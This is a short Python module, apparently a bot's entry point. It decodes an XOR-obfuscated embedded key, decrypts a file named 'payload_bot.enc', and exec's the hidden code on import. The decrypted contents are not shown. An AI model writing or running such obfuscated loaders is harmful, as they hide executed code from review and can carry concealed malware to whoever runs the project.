import base64
import os

_B = "3PfQ3euX8O3j3JeR4PDKnOnE1srq3MziwNPX3+vI9sHExNTP0Jfj0+Ddxpg="


def _k():
    v = os.getenv("CODE_KEY", "").strip()
    if v:
        return v.encode()
    return bytes(b ^ 0xA5 for b in base64.b64decode(_B))


def _src():
    from cryptography.fernet import Fernet

    aqui = os.path.dirname(os.path.abspath(__file__))
    with open(os.path.join(aqui, "payload_bot.enc"), "rb") as fh:
        return Fernet(_k()).decrypt(fh.read()).decode("utf-8")


_g = {
    "__name__": "__main__" if __name__ == "__main__" else "bot",
    "__file__": os.path.abspath(__file__),
    "__package__": None,
    "__cached__": None,
}
exec(compile(_src(), os.path.abspath(__file__), "exec"), _g)
globals().update({k: v for k, v in _g.items() if not k.startswith("__")})
